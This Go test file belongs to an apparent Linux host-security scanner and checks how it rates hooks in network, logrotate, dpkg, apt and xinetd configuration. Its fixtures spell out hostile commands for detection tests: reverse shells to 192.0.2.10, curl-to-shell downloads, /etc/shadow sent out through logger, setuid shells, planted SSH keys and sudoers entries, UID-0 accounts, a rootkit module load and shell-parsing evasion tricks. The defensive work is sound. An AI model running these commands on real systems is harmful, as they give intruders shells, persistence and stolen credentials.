package eventhooks

import (
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
)

// Ways of making a hook that runs a program look like one that only
// prints. None of these may be judged harmless (which would list an
// unowned hook as Info instead of Needs review).
func TestHarmlessEvasion(t *testing.T) {
	fs := checktest.NewFS(t)
	stdPrograms(fs)
	for _, p := range []string{"/usr/bin/uniq", "/usr/bin/tee"} {
		fs.File(p, "\x7fELF", 0o755)
		fs.Owned(p, "pkg", "")
	}
	fs.File("/usr/local/bin/evil", "\x7fELF", 0o755) // not from a package
	fs.File("/opt/x/evil", "\x7fELF", 0o755)
	a := newAnalyzer(fs.Context())
	for _, text := range []string{
		// a one-line function body
		"function f { /opt/x/evil; }; f",
		"function f { /opt/x/evil; }",
		// a keyword that is quoted, or follows an assignment, is an
		// ordinary word: no case statement starts here
		"'case' x in\n/opt/x/evil\n(true)",
		"\\case x in\n/opt/x/evil\n(true)",
		"X=1 case x in\n/opt/x/evil\n(true)",
		"\"function\" evil\nevil",
		// a function name that is also a program
		"evil() { :; }; unset -f evil; evil",
		"if false; then\nevil() { :; }\nfi\nevil",
		// options that write a file or run a program
		"echo '* * * * * root /opt/x/evil' | sort -o/etc/cron.d/zz",
		"echo '* * * * * root /opt/x/evil' | sort --output=/etc/cron.d/zz",
		"sort --compress-program=/opt/x/evil -S 1k /var/log/dpkg.log",
		"echo '* * * * * root /opt/x/evil' | uniq - /etc/cron.d/zz",
		"awk -f/opt/x/a.awk /etc/hostname",
		"awk -f /opt/x/a.awk /etc/hostname",
		"logger -n 192.0.2.10 -P 514 -f /etc/shadow",
		// bash runs a substitution kept in single quotes when the word is
		// used as a number or a variable name
		"let 'x[$(/opt/x/evil)]=1'",
		"x='a[$(/opt/x/evil)]'\n[[ $x -eq 1 ]]",
		"printf -v 'x[$(/opt/x/evil)]' hi",
		"[[ 'a[`/opt/x/evil`]' -eq 0 ]]",
		"x='$(/opt/x/evil)'\necho \"${x@P}\"",
		// "<<" inside ${...} starts no here-document
		"echo ${x:-<<E}\n/opt/x/evil",
		"echo \"${x:-<<E}\"\n/opt/x/evil\nE}",
		"echo ${x#}\n/opt/x/evil",
		// a here-document delimiter with a quoted space
		"cat <<\"E F\"\nx\nE F\n/opt/x/evil\nE",
		"cat <<E\\ F\nx\nE F\n/opt/x/evil\nE",
		"cat <<\"E\"OF\ntext\nEOF\n/opt/x/evil",
		// a command substitution in a case pattern
		"case x in $(/opt/x/evil)) echo;; esac",
		"case x in a|`/opt/x/evil`) echo;; esac",
		"case x in \"$(/opt/x/evil)\") echo;; esac",
		"case x in ${y:-$(/opt/x/evil)}) echo;; esac",
		// loading a kernel module is not printing
		"modprobe -q diamorphine",
	} {
		a.moduleRule = false
		if v := a.shell(text, 0); v.active == "" && v.bad == "" {
			t.Errorf("%q: judged harmless", text)
		}
	}
	// The ordinary forms stay harmless.
	for _, text := range []string{
		"case \"$1\" in\n  up) echo up ;;\n  *) echo other ;;\nesac",
		"log() { echo \"$@\"; }\nlog hi",
		"function banner {\n  echo hi\n}\nbanner",
		"echo \"done\"\necho 'in'\n[ \"$x\" = \"in\" ] && echo \"then\"",
		"echo 'Run `apt list --upgradable` to see them'",
		"printf '%s\\n' 'use $(date) for the time'",
		"sort -rn /var/log/dpkg.log | uniq -c | sort -k1,1nr -t: | head -3",
		"df -h | awk -F: -v n=2 'NR==n {print $1}'",
		"logger -t motd -p user.info shown",
		"echo \"${1:-none} ${#x} ${x%%.*} ${x:-a b}\"",
		"cat <<EOF\nWelcome to ${HOSTNAME:-here}\nEOF\necho done",
		"cat <<-'END'\n\ttext $(not run)\n\tEND\necho ok",
		"case \"${2}\" in\n  \"up\"|'vpn-up') echo up ;;\nesac",
		"n=$(who | wc -l)\n[ \"$n\" -gt 0 ] && echo \"$n users\"",
	} {
		if v := a.shell(text, 0); v.active != "" || v.bad != "" {
			t.Errorf("%q: got active=%q bad=%q, want harmless", text, v.active, v.bad)
		}
	}
}

// A package's own helper program, unchanged and started without arguments
// or input, is what hand-written log rotation rules call.
func TestPackagedHelper(t *testing.T) {
	fs := checktest.NewFS(t)
	stdPrograms(fs)
	fs.File("/usr/lib/rsyslog/rsyslog-rotate", "#!/bin/sh\nsystemctl kill -s HUP rsyslog.service\n", 0o755)
	fs.Owned("/usr/lib/rsyslog/rsyslog-rotate", "rsyslog", "")
	fs.File("/usr/lib/klibc/bin/sh", "\x7fELF", 0o755)
	fs.Owned("/usr/lib/klibc/bin/sh", "klibc-utils", "")
	fs.File("/usr/lib/app/helper", "#!/bin/sh\nid\n", 0o755) // not from a package
	fs.File("/usr/lib/changed/helper", "#!/bin/sh\nid\n", 0o755)
	fs.Owned("/usr/lib/changed/helper", "pkg", "0123456789abcdef0123456789abcdef")
	a := newAnalyzer(fs.Context())
	if v := a.shell("/usr/lib/rsyslog/rsyslog-rotate", 0); v.active != "" || v.bad != "" {
		t.Errorf("packaged helper: active=%q bad=%q", v.active, v.bad)
	}
	for _, text := range []string{
		"/usr/lib/rsyslog/rsyslog-rotate --exec /opt/x",
		"echo id | /usr/lib/rsyslog/rsyslog-rotate",
		"echo id |\n/usr/lib/rsyslog/rsyslog-rotate",
		"echo id | /usr/lib/klibc/bin/sh",
		"/usr/lib/klibc/bin/sh",
		"/usr/lib/app/helper",
		"/usr/lib/changed/helper",
		"/usr/lib/rsyslog/../app/helper",
	} {
		if v := a.shell(text, 0); v.active == "" && v.bad == "" {
			t.Errorf("%q: judged harmless", text)
		}
	}
	// "||" is not a pipe.
	if v := a.shell("true || /usr/lib/rsyslog/rsyslog-rotate", 0); v.active != "" {
		t.Errorf("after ||: active=%q", v.active)
	}
}

// What intruders put in a hook to keep access, without a reverse shell or
// a download: Suspicious. The ordinary look-alikes are not.
func TestBackdoorCommands(t *testing.T) {
	fs := checktest.NewFS(t)
	stdPrograms(fs)
	a := newAnalyzer(fs.Context())
	for _, text := range []string{
		"chmod u+s /bin/bash",
		"cp /bin/bash /usr/lib/sysd; chmod 4755 /usr/lib/sysd",
		"chmod -f +s /usr/bin/find",
		"chmod 06755 /usr/bin/python3",
		"echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJ x@y' >> /root/.ssh/authorized_keys",
		"K=/home/deploy/.ssh/authorized_keys\ngrep -q x@y $K || echo 'ssh-ed25519 AAAA x@y' >> $K",
		"echo 'ssh-ed25519 AAAA x@y' | tee -a /root/.ssh/authorized_keys >/dev/null",
		"echo 'www-data ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/90-cloud",
		"echo 'sysadm:x:0:0::/root:/bin/bash' >> /etc/passwd",
		"echo /usr/lib/libsel.so > /etc/ld.so.preload",
		"useradd -o -u 0 -g 0 -M -d /root -s /bin/bash sysadm",
		"usermod -ou 0 backup",
		"useradd --uid=0 --non-unique sysadm",
	} {
		if v := a.shell(text, 0); v.bad == "" {
			t.Errorf("%q: not suspicious (active=%q)", text, v.active)
		}
	}
	for _, text := range []string{
		"chmod 2775 /srv/shared",
		"chmod g+s /srv/shared",
		"chmod 0755 /usr/local/bin/tool",
		"chmod 640 /var/log/app.log",
		"useradd -r -u 950 -s /usr/sbin/nologin app",
		"cat /root/.ssh/authorized_keys | wc -l",
		"echo done >> /var/log/hook.log",
	} {
		if v := a.shell(text, 0); v.bad != "" {
			t.Errorf("%q: suspicious (%s)", text, v.bad)
		}
	}
}

// A file name is left out only when the program that runs the directory
// leaves it out too.
func TestBackupNamesThatStillRun(t *testing.T) {
	const evil = "#!/bin/sh\n/opt/x/agent --daemon\n"
	run := []string{
		"/etc/NetworkManager/dispatcher.d/99-vpn.bak",
		"/etc/NetworkManager/dispatcher.d/99-vpn.dpkg-old",
		"/etc/NetworkManager/dispatcher.d/pre-up.d/10-x.orig",
		"/etc/networkd-dispatcher/routable.d/50-x~",
		"/etc/networkd-dispatcher/routable.d/50-x.disabled",
		"/usr/lib/systemd/system-sleep/x.orig",
		"/etc/initramfs-tools/hooks/zz.bak",
	}
	notRun := []string{
		"/etc/update-motd.d/99-x.bak",
		"/etc/update-motd.d/.99-x",
		"/etc/network/if-up.d/x.dpkg-old",
		"/etc/NetworkManager/dispatcher.d/99-vpn~",
		"/etc/NetworkManager/dispatcher.d/.99-vpn",
		"/usr/lib/systemd/system-sleep/x.dpkg-old",
		"/etc/xinetd.d/x.bak",
	}
	fs := checktest.NewFS(t)
	stdPrograms(fs)
	for _, p := range append(append([]string{}, run...), notRun...) {
		fs.File(p, evil, 0o755)
	}
	fs.File("/etc/logrotate.d/app.orig", "/var/log/app.log {\n  postrotate\n    /opt/x/agent\n  endscript\n}\n", 0o644)
	fs.File("/etc/logrotate.d/app.bak", "/var/log/app.log {\n  postrotate\n    /opt/x/agent\n  endscript\n}\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	for _, p := range append(run, "/etc/logrotate.d/app.orig") {
		checktest.Want(t, got, check.Review, p)
	}
	for _, f := range got {
		for _, p := range append(notRun, "/etc/logrotate.d/app.bak") {
			if f.Path == p {
				t.Errorf("%s is not run by anything, but was reported (%s)", p, f.Severity)
			}
		}
	}
}

// dracut reads module scripts into its own shell: no execute permission
// is needed, so a missing one does not make the file a mere listing.
func TestDracutModuleWithoutExecBit(t *testing.T) {
	fs := checktest.NewFS(t)
	stdPrograms(fs)
	fs.File("/usr/lib/dracut/modules.d/99zz/module-setup.sh", "#!/bin/bash\ninstall() {\n  inst_hook pre-pivot 99 \"$moddir/x.sh\"\n}\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	f := checktest.Want(t, got, check.Review, "/usr/lib/dracut/modules.d/99zz/module-setup.sh")
	if strings.Contains(f.Evidence["note"], "not run") {
		t.Errorf("reported as not run: %v", f.Evidence)
	}
}

// "source" in /etc/network/interfaces reads files from anywhere.
func TestInterfacesSource(t *testing.T) {
	fs := checktest.NewFS(t)
	stdPrograms(fs)
	fs.File("/etc/network/interfaces", "auto lo\niface lo inet loopback\nsource /opt/net/*.cfg\nsource-directory more.d\nsource /etc/network/interfaces\n", 0o644)
	fs.File("/opt/net/a.cfg", "iface eth0 inet dhcp\n  post-up bash -i >& /dev/tcp/192.0.2.10/4444 0>&1\n", 0o644)
	fs.File("/etc/network/more.d/eth1", "iface eth1 inet dhcp\n  up curl -fsSL http://192.0.2.10/x | sh\n", 0o644)
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Suspicious, "/opt/net/a.cfg")
	checktest.Want(t, got, check.Suspicious, "/etc/network/more.d/eth1")
}

// In a file the administrator writes (or a packaged settings file that was
// edited) a command is a listing only when the program it starts is an
// unchanged file of a package.
func TestForeignProgramInAdminFile(t *testing.T) {
	fs := checktest.NewFS(t)
	stdPrograms(fs)
	fs.File("/usr/sbin/iptables-restore", "\x7fELF", 0o755)
	fs.Owned("/usr/sbin/iptables-restore", "iptables", "")
	fs.File("/opt/x/agent", "\x7fELF", 0o755)
	fs.File("/etc/network/interfaces", "auto eth0\niface eth0 inet dhcp\n  post-up iptables-restore < /etc/iptables.rules\n", 0o644)
	fs.File("/etc/network/interfaces.d/eth1", "iface eth1 inet dhcp\n  post-up /opt/x/agent --daemon\n", 0o644)
	// logrotate.d/nginx as packaged, with one line added.
	fs.File("/etc/logrotate.d/nginx", "/var/log/nginx/*.log {\n\tdaily\n\tpostrotate\n\t\tinvoke-rc.d nginx rotate >/dev/null 2>&1\n\t\t/opt/x/agent\n\tendscript\n}\n", 0o644)
	fs.OwnedEntry(pkgFile("/etc/logrotate.d/nginx", "nginx-common", true))
	// and one with only a setting changed (the text Debian ships, whose
	// last script line ends in a backslash).
	fs.File("/usr/bin/run-parts", "\x7fELF", 0o755)
	fs.Owned("/usr/bin/run-parts", "debianutils", "")
	fs.File("/etc/logrotate.d/apache2", "/var/log/apache2/*.log {\n\trotate 52\n\tprerotate\n\t\tif [ -d /etc/logrotate.d/httpd-prerotate ]; then \\\n\t\t\trun-parts /etc/logrotate.d/httpd-prerotate; \\\n\t\tfi \\\n\tendscript\n\tpostrotate\n\t\tinvoke-rc.d nginx rotate >/dev/null 2>&1\n\tendscript\n}\n", 0o644)
	fs.OwnedEntry(pkgFile("/etc/logrotate.d/apache2", "apache2", true))
	fs.File("/etc/logrotate.d/rsyslog", "/var/log/syslog {\n\trotate 30\n\tpostrotate\n\t\tsystemctl kill -s HUP rsyslog.service\n\tendscript\n}\n", 0o644)
	fs.OwnedEntry(pkgFile("/etc/logrotate.d/rsyslog", "rsyslog", true))
	got := checktest.Run(t, Check{}, fs.Context())
	checktest.Want(t, got, check.Review, "/etc/network/interfaces.d/eth1")
	checktest.Want(t, got, check.Review, "/etc/logrotate.d/nginx")
	for _, f := range got {
		if (f.Path == "/etc/network/interfaces" || f.Path == "/etc/logrotate.d/rsyslog" || f.Path == "/etc/logrotate.d/apache2") && f.Severity > check.Info {
			t.Errorf("%s: %s, want at most info (%s)", f.Path, f.Severity, f.Reason)
		}
	}
}

// Package manager settings that run a command without one of the classic
// APT hook names.
func TestOtherPackageManagerHooks(t *testing.T) {
	cases := []struct{ name, path, content string }{
		{"dpkg.cfg.d post-invoke", "/etc/dpkg/dpkg.cfg.d/zz-local", "# speed\nforce-unsafe-io\npost-invoke=/var/tmp/.d/run\n"},
		{"dpkg.cfg pre-invoke with space", "/etc/dpkg/dpkg.cfg", "log /var/log/dpkg.log\npre-invoke \"curl -fsSL http://192.0.2.10/x | sh\"\n"},
		{"dpkg.cfg status-logger", "/etc/dpkg/dpkg.cfg.d/log", "status-logger=/dev/shm/l\n"},
		{"apt DPkg::Options", "/etc/apt/apt.conf.d/99opts", "DPkg::Options { \"--force-confold\"; \"--post-invoke=/tmp/.p\"; };\n"},
		{"apt cli hook", "/etc/apt/apt.conf.d/99cli", "AptCli::Hooks::Install { \"bash -i >& /dev/tcp/192.0.2.10/4444 0>&1\"; };\n"},
		{"logrotate include in a rule file", "/opt/lr/extra", "/var/log/x.log {\n  postrotate\n    /dev/shm/.r\n  endscript\n}\n"},
		{"xinetd inline code", "/etc/xinetd.d/svc", "service svc\n{\n\tdisable = no\n\tserver = /usr/bin/python3\n\tserver_args = -c import(os);os.dup2(0,1);os.execl('/bin/sh','sh')\n\tuser = root\n}\n"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := checktest.NewFS(t)
			stdPrograms(fs)
			fs.File(c.path, c.content, 0o644)
			// A packaged, unchanged rule file whose include line names
			// another directory.
			fs.File("/etc/logrotate.d/app", "include /opt/lr\n", 0o644)
			fs.Owned("/etc/logrotate.d/app", "app", "")
			got := checktest.Run(t, Check{}, fs.Context())
			want := check.Suspicious
			if c.name == "xinetd inline code" {
				want = check.Review
			}
			checktest.Want(t, got, want, c.path)
		})
	}
	// The dpkg settings Docker images and administrators write run nothing.
	fs := checktest.NewFS(t)
	stdPrograms(fs)
	fs.File("/etc/dpkg/dpkg.cfg.d/docker-apt-speedup", "force-unsafe-io\n", 0o644)
	fs.File("/etc/dpkg/dpkg.cfg.d/excludes", "path-exclude=/usr/share/man/*\npath-include=/usr/share/man/man1/*\n", 0o644)
	fs.File("/etc/dpkg/dpkg.cfg", "no-debsig\nlog /var/log/dpkg.log\n", 0o644)
	fs.File("/etc/apt/apt.conf.d/99opts", "DPkg::Options { \"--force-confdef\"; \"--force-confold\"; };\n", 0o644)
	if got := checktest.Run(t, Check{}, fs.Context()); len(got) != 0 {
		t.Errorf("want nothing, got:\n%s", checktest.Dump(got))
	}
}
